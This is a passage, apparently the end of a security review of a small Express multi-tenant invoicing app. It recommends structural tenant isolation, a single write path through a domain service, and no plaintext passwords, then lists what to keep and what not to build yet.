- Make tenant isolation structural rather than a convention. That means a tenant-bound repository, composite keys and Postgres RLS.
- Route every write, imports included, through one domain service that enforces invoice invariants.
- Replace "first come" setup and body-supplied roles with capability tokens issued by provisioning.
- Stop storing plaintext passwords. Preferably stop owning passwords at all and use an IdP.
- Add CI with tests that assert the README's security claims, so they can't silently become false again.

**Keep:**
- The small Express monolith.
- The habit of deriving `tenantId` from the authenticated user on read paths.
- The explicit invoice state machine (`ALLOWED`) as a concept, moved into the domain layer.
- CSPRNG tokens.
- The deliberately small dependency footprint.

**Refuse to build:**
- Any new write path (integrations, webhooks, bulk APIs, admin tools) until the domain service and the tenant-bound repository exist.
- Any feature that accepts a tenant identifier or role from client input.
- Per-tenant infrastructure, or a microservice split, before the monolith gets its isolation right.
